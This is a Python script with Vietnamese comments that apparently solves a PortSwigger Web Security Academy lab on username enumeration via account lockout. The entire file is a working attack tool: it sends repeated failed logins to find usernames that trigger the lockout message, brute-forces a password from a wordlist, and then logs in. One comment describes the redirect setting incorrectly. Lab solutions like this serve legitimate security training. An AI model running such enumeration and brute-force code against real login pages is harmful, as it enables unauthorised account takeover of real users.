# python authentication_solution_5.py -t https://0aa3004f04f2306e80259974008b0070.web-security-academy.net/ -U credentials\usernames.txt -P credentials\passwords.txt --proxy http://127.0.0.1:8080

import httpx
import re
import argparse
import time
import sys

class AuthenticationExploit:
    def __init__(self, target_url, usernames_wordlist, passwords_wordlist, proxy=None):
        self.url = target_url.rstrip('/')
        self.usernames_wordlist = usernames_wordlist
        self.passwords_wordlist = passwords_wordlist
        
        # Tạo httpx Client với HTTP/2
        self.session = httpx.Client(
            http2=True,           # Bật HTTP/2
            timeout=30,           # Timeout 30s
            verify=False,         # Tắt SSL verify
            proxy=proxy,          # Proxy (1 string)
            follow_redirects=False # Tự động follow redirect
        )

        if proxy:
            print(f"[*] Proxy Traffic: {proxy}")

    def open_file(self, path):
        try:
            with open(path, "r") as file:
                return [line.strip() for line in file.readlines()]
        except FileNotFoundError:
            print(f"[-] Không tìm thấy file: {path}")

    def login(self, username, password, headers=None, follow_redirects=False):
        login_url = f"{self.url}/login"

        data = {
            "username": username,
            "password": password,
        }

        res = self.session.post(login_url, data=data, headers=headers, follow_redirects=follow_redirects)
        
        return res

    def enumeration_username(self):
        file_usernames = self.open_file(self.usernames_wordlist)
        username_found = []

        for username in file_usernames:
            """
            Mỗi lần thử mỗi username gửi liên tục 3 lần request với mật khẩu sai để kiểm tra xem có tồn tại username trong database không
            Vì nếu có sẽ bị block không cho phép login với response message sau
            You have made too many incorrect login attempts. Please try again in 1 minute(s).
            """
            for _ in range(4):
                res = self.login(username=username, password="dummy", follow_redirects=False)
                match = re.findall(r"You\shave\smade\stoo\smany\sincorrect\slogin\sattempts\.\sPlease\stry\sagain\sin\s1\sminute\(s\)\.(?=<\/p>)", res.text)
                if match:
                    print(f"[-] DEBUG: {match}")
                    username_found.append(username)
                    break

        return username_found

    def brute_force_password(self, username):
        file_passwords = self.open_file(self.passwords_wordlist)
        password_found = []

        for password in file_passwords:
            res = self.login(username=username, password=password, follow_redirects=False)
            match1 = re.findall(r"You\shave\smade\stoo\smany\sincorrect\slogin\sattempts\.\sPlease\stry\sagain\sin\s1\sminute\(s\)\.(?=<\/p>)", res.text)
            match2 = re.findall(r"Invalid\susername\sor\spassword\.(?=<\/p>)", res.text)
            if not match1 and not match2:
                print(f"[-] DEBUG: {res.status_code}")
                print(f"[-] DEBUG: {password}")
                password_found.append(password)
                break

        return password_found


def main():
    parser = argparse.ArgumentParser(description="Lab: Username enumeration via account lock")
    parser.add_argument("-t", "--target", required=True, help="Target URL (e.g. https://xxx.web-security-academy.net)")
    parser.add_argument("-U", "--usernames", required=True, help="Usernames wordlist")
    parser.add_argument("-P", "--passwords", required=True, help="Password wordlist")
    parser.add_argument("--proxy", default=None, help="Proxy URL (e.g. http://127.0.0.1:8080)")
    args = parser.parse_args()
    
    exploit_bot = AuthenticationExploit(args.target, args.usernames, args.passwords, args.proxy)
    usernames = exploit_bot.enumeration_username()
    for i, username in enumerate(usernames, start=1):
        print(f"[*] Found {i} username: {username}")

    passwords = exploit_bot.brute_force_password(username=usernames[0])
    for i, password in enumerate(passwords, start=1):
        print(f"[*] Found {i} password: {password}")

    exploit_bot.login(username=usernames[0], password=passwords[0], follow_redirects=False)
    
if __name__ == "__main__":
    main()
